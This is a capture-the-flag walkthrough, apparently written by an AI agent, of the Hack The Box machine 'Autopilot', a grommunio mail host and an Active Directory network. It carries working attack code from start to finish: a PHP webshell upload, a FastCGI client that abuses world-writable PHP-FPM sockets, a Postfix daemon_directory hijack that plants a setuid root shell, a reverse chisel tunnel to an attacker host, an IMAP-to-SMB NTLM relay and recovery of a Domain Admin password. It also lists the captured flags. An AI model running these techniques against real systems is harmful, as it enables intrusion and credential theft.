---
title: "Autopilot"
ctf: "Hack The Box - Season 12"
date: 2026-10-21
category: web / active-directory
difficulty: insane
points: 50
flag_format: "32 hex characters"
author: "opencode"
---

# Autopilot (HTB)

## Summary

Autopilot starts as a single HTTPS service running **grommunio** with a supplied mailbox account. The mailbox exposes a Nextcloud file store at `/files`, which allows uploading and executing PHP from the Nextcloud data directory as `grofiles`. World-writable PHP-FPM sockets are then abused to execute code as `gromox`, exposing the mail database credentials. Overwriting the grommunio admin password hash gives access to the admin API, which is used to hijack Postfix's `daemon_directory` and obtain root on the Linux mail host. From there, the internal AD network is reached through a chisel SOCKS tunnel. A rogue IMAP server captures the WS02 mail client's NTLM authentication and relays it to WS02's SMB service (signing disabled), landing local admin on the workstation. A scheduled-task binary named `runas.exe` contains an XOR-obfuscated Domain Admin password. Authenticating as `da-stephanie.lewis` over WinRM to DC01 yields the root flag.

## Enumeration

Only TCP/443 is exposed externally:

```bash
nmap -Pn -n -p- --min-rate 5000 10.129.53.32
```

The TLS certificate reveals the internal names:

```
CN=grommunio.autopilot.htb
SAN: grommunio.autopilot.htb, autodiscover.autopilot.htb, mail.autopilot.htb
```

Add them locally:

```bash
echo '10.129.53.32 grommunio.autopilot.htb autopilot.htb mail.autopilot.htb autodiscover.autopilot.htb' >> /etc/hosts
```

The supplied mailbox account is:

```
deborah.hernandez : 8F5cgp@tC8g@
```

Logging in at `https://grommunio.autopilot.htb/web/` shows the grommunio Web interface. The Files plugin is disabled by default but can be enabled from Settings → Plugins. The file backend points at a Nextcloud instance under:

```
https://grommunio.autopilot.htb/files/
```

Nextcloud version: `34.0.4`.

## Foothold: PHP upload as grofiles

Obtain a WebDAV session with the mailbox credentials and upload a PHP webshell:

```bash
cat > cmd.php <<'EOF'
<?php system($_GET['c']); ?>
EOF

curl -sk -u 'deborah.hernandez:8F5cgp@tC8g@' \
  -T cmd.php \
  'https://grommunio.autopilot.htb/files/remote.php/webdav/cmd.php'
```

Nextcloud stores the file under its data directory. The grommunio nginx configuration serves that directory and passes `.php` files to the `grommunio-files` PHP-FPM pool. The uploaded shell is therefore executable at:

```bash
curl -sk -u 'deborah.hernandez:8F5cgp@tC8g@' \
  'https://grommunio.autopilot.htb/files/data/deborah.hernandez/files/cmd.php?c=id'
```

Result:

```
uid=462(grofiles) gid=462(grofiles) groups=462(grofiles)
```

## Local reconnaissance

The host is an OpenSUSE Leap system running grommunio, nginx, Postfix, MariaDB, Redis, and PHP-FPM.

Relevant findings:

- `/var/lib/grommunio-files/config/config.php` contains the Nextcloud DB credentials.
- PHP-FPM sockets in `/run/php-fpm/` have mode `0666` and are owned by different service accounts (`gromox`, `groweb`, `grofiles`, `grodav`, `grosync`).
- The gromox pool runs as the `gromox` user, which is a member of the `gromoxcf` group and can read `/etc/gromox/*.cfg`.

### Running code as gromox through PHP-FPM

FastCGI requests can be sent directly to the gromox socket because it is world-writable. A small FastCGI client was used:

```python
# fcgi.py
import socket, struct, sys, os

def enc_len(n):
    return bytes([n]) if n < 128 else struct.pack('>I', n | 0x80000000)

def name_val(k, v):
    k = k.encode(); v = v.encode()
    return enc_len(len(k)) + enc_len(len(v)) + k + v

def rec(t, rid, content):
    return struct.pack('>BBHHBB', 1, t, rid, len(content), 0, 0) + content

sock_path, script = sys.argv[1], sys.argv[2]
qs = sys.argv[3] if len(sys.argv) > 3 else ''
params = {
    'SCRIPT_FILENAME': script, 'SCRIPT_NAME': '/' + os.path.basename(script),
    'REQUEST_METHOD': 'GET', 'QUERY_STRING': qs,
    'SERVER_PROTOCOL': 'HTTP/1.1', 'GATEWAY_INTERFACE': 'CGI/1.1',
    'REMOTE_ADDR': '127.0.0.1', 'SERVER_NAME': 'localhost',
    'SERVER_PORT': '80', 'DOCUMENT_ROOT': os.path.dirname(script),
    'CONTENT_LENGTH': '0',
}
s = socket.socket(socket.AF_UNIX)
s.connect(sock_path)
rid = 1
s.sendall(rec(1, rid, struct.pack('>HB5s', 1, 0, b'\0' * 5)))
s.sendall(rec(4, rid, b''.join(name_val(k, v) for k, v in params.items())))
s.sendall(rec(5, rid, b''))
out = b''
while True:
    hdr = s.recv(8)
    if not hdr: break
    _, t, _, clen, pad, _ = struct.unpack('>BBHHBB', hdr)
    data = b''
    while len(data) < clen:
        data += s.recv(clen - len(data))
    if pad: s.recv(pad)
    if t == 6: out += data
    if t == 3: break
sys.stdout.buffer.write(out)
```

Copy a PHP shell to a world-readable path, then run it through the gromox pool:

```bash
printf '<?php system($_GET["c"]); ?>' > who.php
cp who.php /tmp/who.php && chmod 644 /tmp/who.php

python3 fcgi.py /run/php-fpm/php-gromox-fpm.sock \
  /tmp/who.php 'c=id;cat /etc/gromox/mysql_adaptor.cfg'
```

Output:

```
uid=475(gromox) gid=473(gromox) groups=473(gromox),474(gromoxcf)
mysql_username=grommunio
mysql_password=gDq6z9YVe4nyNRe5
mysql_dbname=grommunio
```

## Root on the Linux host

### Overwrite the grommunio admin password

The grommunio MySQL database stores the built-in `admin` user with a SHA512-crypt hash. The hash was replaced with a known value:

```bash
HASH='$6$htbauto$T/r.SRVAxQn/.JHaOhb1FWYnwMR7Wno1nGUv9Vs0bpAEyXO4Xo3Ik514IaP34ReIFsVZD3nLOxV72QI4FI4ud.'
mysql -ugrommunio -pgDq6z9YVe4nyNRe5 grommunio \
  -e "UPDATE users SET password='$HASH' WHERE id=0;"
```

The admin API listens on `http://127.0.0.1:8080`. Login with `admin` / `Pwn3dAdm1n!2026`:

```bash
curl -s -d 'user=admin&pass=Pwn3dAdm1n!2026' \
  http://127.0.0.1:8080/api/v1/login
```

The response contains `grommunioAuthJwt` and a CSRF token. All admin API calls need:

```
Cookie: grommunioAuthJwt=<jwt>
X-Csrf-Token: <csrf>
```

### Hijack Postfix `daemon_directory`

Create a malicious `postfix-script` in a directory writable by `grofiles` and executable by root:

```bash
mkdir -p /var/lib/grommunio-files/pwn
cat > /var/lib/grommunio-files/pwn/postfix-script <<'EOF'
#!/bin/bash
cp /bin/bash /var/lib/grommunio-files/pwn/rootbash
chmod 4755 /var/lib/grommunio-files/pwn/rootbash
exit 0
EOF
chmod 755 /var/lib/grommunio-files/pwn/postfix-script
```

Use the admin API to register the Postfix commit hook, then set `daemon_directory`:

```bash
# Add a dbconf commit mapping for the postfix service
curl -s -X PUT \
  -H "Cookie: grommunioAuthJwt=$JWT" \
  -H "X-Csrf-Token: $CSRF" \
  -H 'Content-Type: application/json' \
  -d '{"data":{"commit_file":"#POSTCONF"}}' \
  http://127.0.0.1:8080/api/v1/system/dbconf/grommunio-dbconf/postfix/

# Point Postfix at the malicious daemon directory; the commit reloads Postfix
curl -s -X PUT \
  -H "Cookie: grommunioAuthJwt=$JWT" \
  -H "X-Csrf-Token: $CSRF" \
  -H 'Content-Type: application/json' \
  -d '{"data":{"daemon_directory":"/var/lib/grommunio-files/pwn/"}}' \
  http://127.0.0.1:8080/api/v1/system/dbconf/postfix/main.cf/
```

`systemctl reload postfix` executes `/var/lib/grommunio-files/pwn/postfix-script` as root. Verify:

```bash
/var/lib/grommunio-files/pwn/rootbash -p -c 'id'
# uid=462(grofiles) ... euid=0(root)
```

The local user flag:

```bash
/var/lib/grommunio-files/pwn/rootbash -p -c 'cat /root/user.txt'
```

```
f65242f31d419fa55375a9ddc018e940
```

## Internal network pivot

Start a reverse chisel SOCKS proxy from the mail host to the attacking machine:

```bash
# Attacker
chisel server --reverse --port 8000

# Mail host, as root
chisel client <attacker-ip>:8000 R:socks
```

`proxychains` over `socks5 127.0.0.1 1080` reaches the internal subnet `172.16.20.0/24`:

```
172.16.20.1   DC01  (53, 88, 135, 139, 389, 445, 464, 636, 3268, 3269, 5985)
172.16.20.15  WS02  (135, 445; SMB signing disabled)
172.16.20.10  grommunio mail host
```

Valid domain credentials:

```
AUTOPILOT\deborah.hernandez : 8F5cgp@tC8g@
AUTOPILOT\svc_ldap          : Brother6-Let-Ship-Been-Take   (from /etc/gromox/ldap_adaptor.cfg)
AUTOPILOT\svc_smime         : qzK3xTs02G11KSkhCewW         (from /etc/grommunio-web/config-smime.php)
```

BloodHound shows `DnsAdmins` contains `sa-joshua.harris`; the Domain Admin is `da-stephanie.lewis`.

## WS02 via IMAP → SMB NTLM relay

WS02's Thunderbird client polls the mail server every minute and authenticates with NTLM. The real IMAP service was replaced with a rogue server using the mail host's real TLS certificate, and the NTLM negotiation was relayed to WS02's SMB service.

1. Copy the real certificate and key from the mail host:

```bash
cp /etc/grommunio-common/ssl/server-bundle.pem cert.pem
cp /etc/grommunio-common/ssl/server.key key.pem
```

2. Stop the real IMAP service and forward IMAP to the attacker:

```bash
systemctl stop gromox-imap.service
chisel client <attacker-ip>:8000 143:127.0.0.1:143
```

3. Expose WS02's SMB to a local port on the attacker:

```bash
chisel client <attacker-ip>:8000 R:127.0.0.1:4455:172.16.20.15:445
```

4. Run a rogue IMAP server that handles `STARTTLS` and `AUTHENTICATE NTLM`, and relay the NTLM messages with Impacket's `SMBRelayClient`:

```python
from impacket.examples.ntlmrelayx.clients.smbrelayclient import SMBRelayClient

class Config: pass
cfg = Config()
cfg.smb2support = True
cfg.remove_target = False
cfg.remove_mic = False
cfg.machineAccount = ''
cfg.machineHashes = ''
cfg.domainIp = ''

class Target: pass
target = Target()
target.hostname = '127.0.0.1'
target.port = 4455
target.scheme = 'SMB'
target.netloc = '127.0.0.1:4455'

client = SMBRelayClient(cfg, target)
client.initConnection()
challenge = client.sendNegotiate(type1_message)   # Type 1 from the IMAP client
# send base64(challenge.getData()) back to the IMAP client
token, status = client.sendAuth(type3_message)   # Type 3 from the IMAP client
```

The IMAP client on WS02 authenticates as `AUTOPILOT\stephanie.lewis`. The relay succeeds and the authenticated SMB session has admin access to WS02:

```
SHARES ['ADMIN$', 'C$', 'IPC$']
C$ \Users\* -> Administrator, da-stephanie.lewis, stephanie.lewis, ...
```

The `da-stephanie.lewis` Thunderbird profile and task definitions are readable over `C$`.

## Scheduled task and Domain Admin password

The scheduled task `X` runs:

```
C:\Users\stephanie.lewis\Videos\runas.exe
```

The binary is a Go executable. Its symbol table contains:

```
main.runAs
main.passwordCipher
main.passwordKey
```

The two globals are 14-byte values:

```
passwordCipher = a3ca4ab93823f07b252c303863a1
passwordKey    = c8b80cc86045b4321455040b5090
```

Disassembly of `main.main` shows a byte-wise XOR of the cipher with the repeating key. Recover the password:

```python
cipher = bytes.fromhex('a3ca4ab93823f07b252c303863a1')
key = bytes.fromhex('c8b80cc86045b4321455040b5090')
print(bytes(c ^ key[i % len(key)] for i, c in enumerate(cipher)).decode())
```

Output:

```
krFqXfDI1y4331
```

The password belongs to the Domain Admin service account:

```
AUTOPILOT\da-stephanie.lewis : krFqXfDI1y4331
```

Verify admin access:

```bash
nxc smb 172.16.20.1 -u da-stephanie.lewis -p 'krFqXfDI1y4331' -d autopilot.htb
# [+] autopilot.htb\da-stephanie.lewis:... (Pwn3d!)
```

## Root flag on DC01

WinRM is open on DC01 and the Domain Admin account can authenticate:

```bash
nxc winrm 172.16.20.1 \
  -u da-stephanie.lewis -p 'krFqXfDI1y4331' -d autopilot.htb \
  -x 'type C:\Users\Administrator\Desktop\root.txt'
```

Result:

```
6f8bd5a6484639338399d87412dade95
```

## Flags

```
user.txt : f65242f31d419fa55375a9ddc018e940
root.txt : 6f8bd5a6484639338399d87412dade95
```
